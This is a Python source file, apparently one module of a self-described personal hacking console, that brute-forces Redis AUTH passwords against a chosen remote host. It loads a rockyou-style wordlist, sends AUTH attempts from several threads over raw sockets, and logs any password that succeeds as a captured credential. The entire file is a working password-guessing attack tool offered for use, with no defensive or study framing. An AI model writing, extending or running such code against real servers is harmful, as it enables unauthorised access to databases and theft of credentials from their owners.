# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_redis_brute.py — NEW FILE. Redis AUTH brute.
import socket
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_redis_brute",
    "category": "creds",
    "description": "Redis AUTH brute — if password protected",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "6379",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "2000",
    "THREADS": "3",
    "TIMEOUT": "5",
}
REQUIRED = ["RHOST", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "stop": False}


def _try_password(host, port, password, timeout, findings):
    if _state["stop"]:
        return False
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        s.sendall(f"AUTH {password}\r\n".encode())
        resp = s.recv(256).decode("utf-8", "ignore")
        s.close()
        if "+OK" in resp:
            with _lock:
                found(f"Password - {password} found.")
                _state["found"] = True
                if findings:
                    findings.add_cred("redis", password, host, service="redis")
                _state["stop"] = True
            return True
    except Exception:
        pass
    return False


def _worker(host, port, q, delay, timeout, max_attempts, findings):
    while not _state["stop"]:
        try:
            pw = q.get(timeout=2)
        except Exception:
            return
        if pw is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                _state["stop"] = True
                return
            _state["attempts"] += 1
        _try_password(host, port, pw, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    host = options["RHOST"].strip()
    port = int(options.get("RPORT", "6379"))
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "2000"))
    threads = max(1, min(8, int(options.get("THREADS", "3"))))
    timeout = int(options.get("TIMEOUT", "5"))

    module("REDIS AUTH BRUTE")
    info(f"Target: {host}:{port}")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "stop": False})
    q = _q.Queue()
    for p in pwds:
        q.put(p)
    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_worker,
                             args=(host, port, q, delay, timeout, max_attempts, findings),
                             daemon=True)
        t.start()
        workers.append(t)
    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["found"]:
        success(f"Redis AUTH cracked in {_state['attempts']} attempts ({elapsed:.1f}s)")
    else:
        info(f"Redis AUTH — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
